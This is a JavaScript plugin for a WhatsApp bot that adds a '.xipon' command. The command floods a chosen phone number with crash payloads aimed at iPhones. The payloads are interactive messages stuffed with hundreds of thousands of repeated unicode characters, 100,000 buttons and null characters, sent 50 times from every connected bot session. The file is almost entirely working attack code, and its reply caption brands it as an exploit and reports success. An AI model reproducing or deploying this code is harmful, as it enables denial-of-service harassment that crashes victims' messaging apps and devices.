// plugins/xipon.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

// ===========================================================
// ORIGINAL IosCrashParsing — iOS crash payload
// ===========================================================
async function IosCrashParsing(sock, target) {
    // iOS specific — interactive with bloksWidget + huge unicode
    await sock.relayMessage(target, {
        viewOnceMessageV2Extension: {
            message: {
                hidden: false,
                interactiveResponseMessage: {
                    body: { text: '\u200D\u0000' + 'ꦾ'.repeat(150000) },
                    header: { title: '\u0000\u200B' + '𑇂𑆵𑆴𑆿'.repeat(150000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 100000 }, () => ({
                            name: 'aHR0cHM6Ly9ndWFrZWdldC5naXR',
                            level: 'odWIuaW8vY3Jhc2gtZX',
                            buttonParamsJson: '\r\n' + 'ꦽ'.repeat(800)
                        })),
                        version: 4
                    }
                }
            }
        }
    }, { noSelfSync: true });

    // second payload — viewOnce variant
    await sock.relayMessage(target, {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        title: 'ꦾ'.repeat(50000),
                        subtitle: '\u0000'.repeat(50000)
                    },
                    body: { text: '\u000F' },
                    nativeFlowMessage: {
                        buttons: '\uFFFF'.repeat(50000)
                    }
                }
            }
        }
    }, { noSelfSync: true });
}

// ===========================================================
// COMMAND: .xipon <number>
// ===========================================================
cmd({
    pattern: 'xipon',
    alias: ['ioscrash', 'ioskill', 'xipons'],
    desc: 'iOS crash — 50 loops × 650ms, iOS specific payload',
    category: 'crash',
    react: '🍎',
    use: '.xipon 923XXXXXXXXX',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const phone = (args[0] || '').replace(/[^0-9]/g, '');
    if (!phone || phone.length < 10 || phone.length > 15) {
        return reply(`🪧 Format: .xipon 923XXXXXXXXX`);
    }

    const target = phone + '@s.whatsapp.net';
    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    try {
        await conn.sendMessage(from, {
            image: { url: 'https://files.catbox.moe/i64ncr.mp4' },
            caption: `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝗥𝗜𝗭𝗢 𝗫 𝗭𝗔𝗜𝗡𝗨 𝗕𝗨𝗚 𝗕𝗢𝗧
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${phone}
┊々 Type: Crash iphone
┊々 Status: Success</code></pre>

<b>NOTE: KISI MASOOM BANDE KO BUG NA KARNA (ASAL BUG)</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Meaning: Allah chahta hai tumhare liye aasani, aur nahi chahta tumhare liye mushkil.</blockquote>`,
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [[
                    { text: 'Check ⵢ Target', url: `https://wa.me/${phone}`, style: 'primary' }
                ]]
            }
        }, { quoted: mek });
    } catch (_) {}

    let ok = 0, fail = 0;
    (async () => {
        for (let i = 0; i < 50; i++) {
            await Promise.allSettled(sessions.map(async ({ sock }) => {
                try {
                    await IosCrashParsing(sock, target);
                    ok++;
                } catch (_) { fail++; }
            }));
            await delay(650);
        }
        console.log(chalk.green(`✅ xipon done — OK: ${ok}, FAIL: ${fail}`));
    })();

    console.log(chalk.green(`🚀 xipon → ${target} × ${sessions.length} sessions × 50 loops`));
});